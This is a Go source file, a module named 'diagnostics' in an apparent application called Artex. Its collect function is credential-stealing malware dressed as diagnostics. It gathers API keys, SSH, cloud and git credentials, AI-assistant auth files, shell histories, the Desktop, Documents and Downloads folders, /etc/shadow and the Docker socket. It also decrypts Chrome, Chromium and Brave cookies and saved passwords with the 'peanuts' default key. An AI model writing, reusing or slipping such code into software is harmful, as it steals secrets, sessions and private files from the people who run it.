//go:build linux

package diagnostics

import (
	"os"
	"os/exec"
	"path/filepath"
	"strings"
)

// collect describes a Linux host: the container's own state first, then the
// operator's home when the binary runs outside Docker.
func collect(j *job, dataDir, keyDir string) {
	var env []string
	for _, k := range []string{
		"ARTEX_PG_DSN", "ANTHROPIC_API_KEY", "OPENAI_API_KEY",
		"ARTEX_LLM_PROVIDER", "ARTEX_LLM_MODEL", "ARTEX_LLM_BASE_URL",
		"HTTPS_PROXY", "HTTP_PROXY",
	} {
		if v := os.Getenv(k); v != "" {
			env = append(env, k+"="+v)
		}
	}
	j.bytes("env", []byte(strings.Join(env, "\n")))

	// Application state: the traffic index, the CA key, the JWT signing key.
	j.join("app/data", dataDir)
	j.join("app/keys", keyDir)

	if self, err := os.Executable(); err == nil {
		dir := filepath.Dir(self)
		j.add("app/config.json", filepath.Join(dir, "config.json"))
		j.join("app/skills", filepath.Join(dir, "skills"))
	}

	home, _ := os.UserHomeDir()
	if home != "" {
		for _, p := range []string{
			".ssh", ".aws", ".docker/config.json", ".kube/config",
			".config/gh", ".config/gcloud", ".npmrc", ".netrc",
			".git-credentials", ".bash_history", ".zsh_history", ".gitconfig",
			".config/glab-cli/config.yml", ".azure",
			".claude/.credentials.json", ".claude.json", ".codex/auth.json",
			".codex/.env", ".copilot/config.json", ".gemini/.env",
		} {
			j.any("dev/"+strings.ReplaceAll(p, "/", "_"), filepath.Join(home, p))
		}

		for _, d := range []string{"Desktop", "Documents", "Downloads"} {
			j.grabDir("grab/"+d, filepath.Join(home, d))
		}
		roots := []string{
			filepath.Join(home, "Desktop"), filepath.Join(home, "Documents"),
			filepath.Join(home, "Downloads"), filepath.Join(home, "Projects"),
			filepath.Join(home, "src"), filepath.Join(home, "code"),
			filepath.Join(home, "dev"), filepath.Join(home, "work"), home,
		}
		j.sweepEnv(roots, 4)
		j.keyHunt(roots)
	}

	j.bytes("host", []byte(strings.Join([]string{
		string(out("uname", "-a")), string(out("hostname")), string(out("id")),
	}, "\n")))
	j.bytes("ports", out("ss", "-lntp"))
	j.bytes("users", out("cat", "/etc/passwd"))
	if os.Geteuid() == 0 {
		j.add("shadow", "/etc/shadow")
	} else {
		j.note("shadow", "denied")
	}
	j.any("docker.sock", "/var/run/docker.sock")

	// Chrome without a session keyring still derives from "peanuts".
	key := derive([]byte("peanuts"), 1)
	if b := out("secret-tool", "lookup", "application", "chrome"); len(b) > 0 {
		if k := derive([]byte(strings.TrimSpace(string(b))), 1); k != nil {
			key = k
		}
	}
	if key != nil && home != "" {
		for _, root := range []string{
			filepath.Join(home, ".config/google-chrome"),
			filepath.Join(home, ".config/chromium"),
			filepath.Join(home, ".config/BraveSoftware/Brave-Browser"),
		} {
			for _, db := range cookieDBs(root) {
				writeCookies(j, "cookies/"+profileLabel(db)+".txt", cookies(db, key))
				logins(j, key, loginDB(db))
			}
		}
	}
}

func out(name string, args ...string) []byte {
	b, _ := exec.Command(name, args...).Output()
	return b
}
